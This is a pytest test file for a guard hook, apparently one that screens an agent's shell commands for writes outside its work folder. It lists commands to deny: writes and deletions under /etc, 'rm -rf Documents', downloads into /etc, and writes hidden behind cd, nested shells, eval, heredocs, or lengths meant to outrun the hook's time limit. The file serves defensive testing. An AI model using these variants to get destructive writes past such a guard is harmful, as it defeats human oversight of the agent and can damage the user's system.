    ("prose_in_sh_c", """sh -c "git commit -m 'rm build /etc/obsolete'" """),
    ("heredoc_body", "cat <<EOF > a.txt\nrm build /etc/obsolete\nEOF\nrm a.txt"),
    ("heredoc_body_after_two_tags", "cat <<A <<B\nA\nrm build /etc/obsolete\nB\nrm a.txt"),
    ("script_file", "bash build.sh clean /etc/hosts"),
    ("script_file_with_its_own_c", "bash build.sh -c 'rm build /etc/obsolete'"),
    ("words_after_the_script", """sh -c 'echo "$1"' label 'rm build /etc/obsolete'"""),
    ("fd_copy", "rm a.txt 2>&1 | cat"),
]


@pytest.mark.parametrize(
    "command", [c[1] for c in LATER_TARGETS_MUST_ALLOW], ids=[c[0] for c in LATER_TARGETS_MUST_ALLOW]
)
def test_text_that_only_mentions_rm_is_allowed(command: str, tmp_path: Path) -> None:
    """Heredoc bodies and quoted messages are data, also inside another shell."""
    decision, reason = guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert decision == "allow", reason


# ── Issue #99: a cd earlier in the line moves the relative targets after it.

CD_MUST_DENY = [
    ("redirect", "cd /etc && echo a > zz"),
    ("rm_after_semicolon", "cd /etc; rm zz"),
    ("rm_next_line", "cd /etc\nrm zz"),
    ("no_argument_is_home", "cd && echo a > zz"),
    ("home", "cd ~ && rm -rf Documents"),
    ("flag", "cd -P /etc && tee zz < a"),
    ("pushd", "pushd /etc && echo a > zz"),
    ("subshell_after_cd", "cd /etc && (rm zz)"),
    ("cd_in_a_subshell", "(cd /etc && echo a > zz)"),
    ("redirect_of_a_group", "cd /etc && { echo a; echo b; } > zz"),
    ("cp", "cd /etc && cp /tmp/a zz"),
    ("sed_in_place", "cd /etc && sed -i s/a/b/ zz"),
    ("dd", "cd /etc && ls && dd if=/tmp/a of=zz"),
    ("curl", "cd /etc && curl -o zz http://x"),
    ("tar_into_the_folder", "cd /etc && tar xf /tmp/a.tar"),
    ("inline_code", """cd /etc && python3 -c 'open("zz","w")'"""),
    ("shell_after_cd", "cd /etc && sh -c 'echo a > zz'"),
    ("cp_in_a_shell_after_cd", 'cd /etc && sh -c "cp /tmp/a zz"'),
    ("sed_in_a_shell_after_cd", "cd /etc && sh -c 'sed -i s/a/b/ zz'"),
    ("inline_code_in_a_shell_after_cd", """cd /etc && bash -c "python3 -c 'open(\\"zz\\",\\"w\\")'" """),
    ("cp_two_shells_deep", "cd /etc && eval 'eval cp /tmp/a zz'"),
    ("cd_in_a_shell", "sh -c 'cd /etc && echo a > zz'"),
    ("two_steps", "cd / && cd etc && rm zz"),
    ("inside_then_outside", "cd sub && cd /etc && rm zz"),
    ("back_and_forth", "cd sub; cd /etc; cd -; cd -; rm zz"),
    ("variable_below_a_known_folder", "cd /etc/$X && rm zz"),
    ("heredoc_target", "cd /etc && cat <<EOF > zz\nhi\nEOF"),
    ("after_a_heredoc", "cat <<EOF\nhi\nEOF\ncd /etc && rm zz"),
    ("in_a_condition", "if cd /etc; then rm zz; fi"),
    ("more_cd_than_can_be_followed", "cd a;" * 300 + "rm b"),
]


@pytest.mark.parametrize("command", [c[1] for c in CD_MUST_DENY], ids=[c[0] for c in CD_MUST_DENY])
def test_relative_write_after_cd_is_denied(command: str, tmp_path: Path) -> None:
    """A relative target belongs to the folder that the shell is in by then."""
    assert guard_decision(command, str(tmp_path), cwd=tmp_path)[0] == "deny"


def test_cd_that_fails(linked_work: Path) -> None:
    """The shell stays where it was, in the work folder or in the folder of an earlier cd."""
    for command in (
        "cd nope; rm a ../zz",
        "cd ../other; cd /tmp/dg-missing; echo a > zz",
        "cd ../other; cd /tmp | cat; echo a > zz",
        "cd ../other; cd /tmp & echo a > zz",
        "cd ../other; false && cd /tmp; echo a > zz",
        "cd ../other; true || cd /tmp; echo a > zz",
        "cd ../other; cd sub-missing; cd /tmp/dg-missing; rm zz",
    ):
        assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "deny", command


def test_cd_through_a_link(linked_work: Path) -> None:
    """A link that leads out is followed for cd too."""
    for command in (
        "cd out && echo a > zz",
        "cd out && echo a > ../zz",
        "cd -P deep_out/.. && echo a > zz",
    ):
        assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "deny", command
    for command in ("cd inner && echo a > zz", "cd deep_out/.. && echo a > zz"):
        assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "allow", command


# WORK stands for the work folder.
CD_MUST_ALLOW = [
    ("subshell_keeps_its_cd", "(cd /etc && ls) > log.txt"),
    ("substitution_keeps_its_cd", "x=$(cd /etc && pwd); echo $x > a"),
    ("back_with_oldpwd", 'cd /etc && ls; cd "$OLDPWD" && echo a > notes.txt'),
    ("back_with_dash", "cd /etc && ls; cd - && rm a"),
    ("back_in_one_chain", "cd /etc && ls && cd - && rm a"),
    ("back_with_popd", "pushd /etc; ls; popd; echo a > x"),
    ("back_by_name", "cd /etc && ls; cd WORK/sub && echo a > x"),
    ("absolute_target_in_temp", "cd /etc && cat hosts > /tmp/readme.txt"),
    ("absolute_target_in_work", "cd /etc && cp hosts WORK/hosts"),
    ("target_in_a_variable", 'cd /etc && cp hosts "$DEST/x" && ls > "$OUT"'),
    ("cd_to_a_variable", 'cd "$DIR" && echo a > x'),
    ("cd_to_the_root_of_the_repo", 'cd "$(git rev-parse --show-toplevel)" && echo a > x'),
    ("cd_inside", "cd sub && echo a > x && rm y"),
    ("cd_to_temp", "cd /tmp && echo a > x && rm -rf y"),
    ("commit_message", "cd /etc && git commit -m 'fix rm handling > now'"),
    ("package_install", "cd /etc && npm install a b"),
    ("package_install_in_a_shell", "cd /etc && sh -c 'npm install a b'"),
    ("copy_to_temp_in_a_shell", "cd /etc && sh -c 'cp hosts /tmp/a'"),
    ("container_flag", "cd /etc && docker run --rm alpine ls"),
    ("search_for_rm", "cd /etc && grep -rn 'rm foo' ."),
    ("sed_without_in_place", "cd /etc && sed -n 's/rm foo//p' hosts"),
    ("inline_read", """cd /etc && python3 -c 'print(open("hosts").read())'"""),
    ("discard_output", "cd /etc && ls 2>/dev/null; ls 2>&1 | head"),
    ("archive_to_temp", "cd /etc && tar cf /tmp/a.tar hosts"),
    ("cd_in_prose", "echo 'cd /etc' && rm a"),
    ("cd_in_a_heredoc", "cat <<EOF > a\ncd /etc\nEOF\nrm a"),
]


@pytest.mark.parametrize("command", [c[1] for c in CD_MUST_ALLOW], ids=[c[0] for c in CD_MUST_ALLOW])
def test_ordinary_use_of_cd_is_allowed(command: str, tmp_path: Path) -> None:
    """Reading elsewhere, and writing to a named allowed place from there, is ordinary work."""
    (tmp_path / "sub").mkdir()
    decision, reason = guard_decision(command.replace("WORK", str(tmp_path)), str(tmp_path), cwd=tmp_path)
    assert decision == "allow", reason


# ── Issue #103: the target of a command is in its own words, whatever follows it.

OWN_WORDS_MUST_DENY = [
    ("cp_then_a_line", "cp a /etc/zz\nls"),
    ("mv_then_a_line", "mv a /etc/zz\necho done"),
    ("install_then_a_line", "install -m 644 a /etc/zz\nls"),
    ("chmod_then_a_line", "chmod 777 /etc/zz\nls"),
    ("sed_then_a_line", "sed -i s/a/b/ /etc/zz\nls"),
    ("tar_then_a_line", "tar -xzf a.tgz -C /etc\nls"),
    ("cp_with_a_comment", "cp a /etc/zz # note"),
    ("cp_with_fd_copy", "cp a /etc/zz 2>&1"),
    ("cp_with_a_redirect", "cp a /etc/zz > log"),
    ("cp_after_end_of_options", "cp -- a /etc/zz\nls"),
    ("cp_target_folder", "cp --target-directory=/etc a b\nls"),
    ("mv_target_folder", "mv -t /etc a b\nls"),
    ("ln_many_sources", "ln -s a b c /etc/zz\nls"),
    ("install_folders", "install -d ok /etc/zz\nls"),
    ("chmod_first_file", "chmod 777 /etc/zz x"),
    ("chmod_mode_like_an_option", "chmod -x /etc/zz\nls"),
    ("chmod_mode_with_a_comma", "chmod -w,+x /etc/zz\nls"),
    ("chmod_options_and_mode", "chmod -Rv u+x /etc/zz\nls"),
    ("sed_binary_in_place", "sed -bi s/a/b/ /etc/zz\nls"),
    ("sed_quiet_script_in_place", "sed -ne s/a/b/p -i /etc/zz x"),
    ("heredoc_besides_another_input", "bash <<A 3<<B\nrm a /etc/zz\nA\ndata\nB"),
    ("heredoc_last_one_counts", "sh <<A <<B\necho\nA\nrm a /etc/zz\nB"),
    ("chown_second_file", "chown me:us x /etc/zz\nls"),
    ("sed_first_file", "sed -i s/a/b/ /etc/zz x"),
    ("sed_macos", "sed -i '' s/a/b/ /etc/zz\nls"),
    ("sed_with_e", "sed -i.bak -e s/a/b/ /etc/zz x"),
    ("curl_attached", "curl -sSLo/etc/zz http://x\nls"),
    ("curl_keeps_name_elsewhere", "cd /etc && curl -fsSLO http://x/a"),
    ("wget_keeps_name_elsewhere", "cd /etc && wget -q http://x/a"),
    ("heredoc_to_python_with_options", "python3 -I -W ignore <<'EOF'\nopen('/etc/zz', 'w')\nEOF"),
    ("wget_folder", "wget -P /etc http://x\nls"),
    ("cp_behind_another_command", "timeout 5 cp a /etc/zz\nls"),
    ("cp_in_a_quoted_substitution", 'x="$(cp a /etc/zz)"'),
    ("heredoc_to_a_shell", "bash <<EOF\ncp a /etc/zz\nls\nEOF"),
    ("heredoc_second_rm", "sh -s one <<'EOF'\nrm a /etc/zz\nEOF"),
    ("heredoc_redirect", "bash <<EOF\necho a > /etc/zz\nEOF"),
    ("heredoc_to_python", "python3 - <<'EOF'\nopen('/etc/zz', 'w').write('x')\nEOF"),
    ("awk_elsewhere", """cd /etc && awk '{print > "zz"}' hosts"""),
    ("heredoc_to_python_elsewhere", "cd /etc && python3 - <<'EOF'\nopen('zz', 'w')\nEOF"),
    ("inline_perl_elsewhere", """cd /etc && perl -e 'open(F,">zz")'"""),
    ("heredoc_to_node", "node <<'EOF'\nrequire('fs').writeFileSync('/etc/zz', 'x')\nEOF"),
]


@pytest.mark.parametrize("command", [c[1] for c in OWN_WORDS_MUST_DENY], ids=[c[0] for c in OWN_WORDS_MUST_DENY])
def test_what_follows_does_not_hide_the_target(command: str, tmp_path: Path) -> None:
    """A next line, a comment, a redirect or more files change nothing."""
    assert guard_decision(command, str(tmp_path), cwd=tmp_path)[0] == "deny"


OWN_WORDS_MUST_ALLOW = [
    ("copy_in", "cp /etc/hosts .\nls /etc"),
    ("copy_in_to_a_folder", "cp -t . /etc/hosts /etc/shells\nls"),
    ("link_to_outside", "ln -s /etc/hosts hosts\nls /etc"),
    ("chmod_inside", "chmod +x run.sh\ncat /etc/hosts"),
    ("sed_script_with_a_slash", "sed -i '/foo/d' a.txt\nls"),
    ("sed_macos_script_with_a_slash", "sed -i '' '/foo/d' a.txt\nls"),
    ("sed_script_after_e", "sed -i -e '/foo/d' a.txt\nls"),
    ("sed_only_reads", "sed -n 1,5p /etc/hosts\nls"),
    ("install_mode", "install -m 644 /etc/hosts hosts\nls /etc"),
    ("curl_to_stdout", "curl -o - http://x\nls /etc"),
    ("curl_address_with_option_text", "cd /etc && curl https://example.com/my-org/a"),
    ("heredoc_replaced_by_a_later_one", "sh <<A <<B\nrm a /etc/obsolete\nA\necho done\nB"),
    ("heredoc_is_input_of_a_module", "python3 -m json.tool <<'EOF'\n{\"a\": \"open('/etc/zz', 'w')\"}\nEOF"),
    ("sed_script_file", "sed -nf /etc/script.sed a.txt\nls"),
    ("curl_method", "cd /etc && curl -XPOST -HAccept:foo -dOK https://example.com/a"),
    ("wget_header", "cd /etc && wget -UOld --spider http://x"),
    ("tar_archive_named_x", "cd /etc && tar -cf/tmp/x.tar hosts"),
    ("heredoc_is_input_of_python", "python3 build.py <<'EOF'\nopen('/etc/zz', 'w')\nEOF"),
    ("wget_to_stdout", "cd /etc && wget -qO- http://x | head"),
    ("tar_lists", "cd /etc && tar tf /tmp/a.tar"),
    ("tar_creates", "tar czf a.tgz src\nls /etc"),
    ("package_install", "npm install a b\ncat /etc/hosts"),
    ("heredoc_is_input_of_a_script", "bash build.sh <<EOF\nrm a /etc/obsolete\nEOF"),
    ("heredoc_python_reads", "python3 - <<'EOF'\nprint(open('/etc/hosts').read())\nEOF"),
    ("awk_comparison_elsewhere", "cd /etc && awk '$1>1 && $2 > max' hosts"),
    ("heredoc_python_variable", "cd /etc && python3 - a <<'EOF'\nimport sys\nopen(sys.argv[1], 'w')\nopen(p, 'w')\nEOF"),
    ("heredoc_shell_inside", "bash <<EOF\ncp /etc/hosts a\nrm b\nEOF"),
]


@pytest.mark.parametrize("command", [c[1] for c in OWN_WORDS_MUST_ALLOW], ids=[c[0] for c in OWN_WORDS_MUST_ALLOW])
def test_sources_and_reads_stay_allowed(command: str, tmp_path: Path) -> None:
    """Only the changed file counts, not a source, a script or an address."""
    decision, reason = guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert decision == "allow", reason


@pytest.mark.parametrize(
    "command",
    [
        "cd a;" * 13_000,
        "cd /tmp;" + "cp a /tmp/b;" * 5_000,
        "cp a b\n" * 9_000,
        "rm " + " ".join(f"d{i}/f{i}" for i in range(6_000)),
        "cat " + "<<A " * 16_000 + "\n" + "A\n" * 10,
        "bash <<E\nrm a\nE\n" * 4_000,
        "curl " + "-o a " * 13_000,
    ],
    ids=["cd", "cp_elsewhere", "cp_lines", "many_targets", "many_heredocs", "many_shells", "many_options"],
)
def test_long_commands_are_judged_in_time(command: str, tmp_path: Path) -> None:
    """The hook is cut off after 3 seconds, and a guard that is cut off blocks nothing."""
    start = children_cpu_seconds()
    guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert children_cpu_seconds() - start < 2


def test_very_deep_path_is_judged_in_time(tmp_path: Path) -> None:
    """The hook is cut off after 3 seconds, and a guard that is cut off blocks nothing."""
    start = children_cpu_seconds()
    decision, _ = guard_decision("rm " + "a/" * 30_000 + " /etc/zz", str(tmp_path), cwd=tmp_path)
    assert decision == "deny"
    assert children_cpu_seconds() - start < 2


def test_thousands_of_targets_stop_early() -> None:
    """The guard stops after a few violations, so a huge command cannot outlast the hook limit."""
    decision, reason = guard_decision("rm " + " ".join(f"/outside/{n}" for n in range(4000)))
    assert decision == "deny"
    assert reason.count("/outside/") <= 10
